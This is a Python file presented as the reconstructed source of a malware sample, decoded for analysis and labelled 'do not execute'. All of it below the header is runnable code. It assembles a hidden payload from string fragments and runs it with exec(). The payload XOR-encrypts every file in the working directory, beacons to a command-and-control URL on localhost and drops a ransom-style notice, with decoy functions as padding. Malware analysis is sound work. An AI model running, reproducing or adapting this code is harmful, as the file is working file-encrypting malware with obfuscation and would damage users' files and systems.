###############################################################################
# RECONSTRUCTED SOURCE - variant_E_exec.py
# Decoded from variant_E_exec.py.pack using single-byte XOR with key 42.
#
# WARNING: This is MALICIOUS code (ransomware / file encryptor + C2 beacon).
# Reconstructed for analysis purposes only. DO NOT EXECUTE.
###############################################################################

import base64          # imported but never used -- red herring

def a():
    return """# -- part1 --
import os
import urllib.request

def g1(d):
    for n in os.listdir(d):
        p = os.path.join(d, n)
        if os.path.isfile(p):
            try:
"""

def b():
    return """                with open(p, "rb") as r:
                    data = r.read()
                t = d1(data)
                with open(p + ".pack", "wb") as w:
                    w.write(t)
            except:
                pass
"""

def c():
    return """
def d1(x):
    key = 42
    return bytes([b ^ key for b in x])
"""

def d():
    return """
def g2():
    try:
        u = "http://localhost:8000/" + "chk"
        urllib.request.urlopen(u)
    except:
        pass
"""

def e():
    return """
def g3():
    try:
        with open("README_PROCESSED.txt", "w") as f:
            f.write("Your files have been processed.")
    except:
        pass
"""

def z():
    alpha = [i * 3 for i in range(10)]
    beta = sum(alpha)
    if beta == -1:
        print("never happens")

def assemble():
    return "".join([
        a(),
        b(),
        c(),
        d(),
        e()
    ])

payload = assemble()
z()

namespace = {}
exec(payload, namespace)

namespace["g1"](".")
namespace["g2"]()
namespace["g3"]()
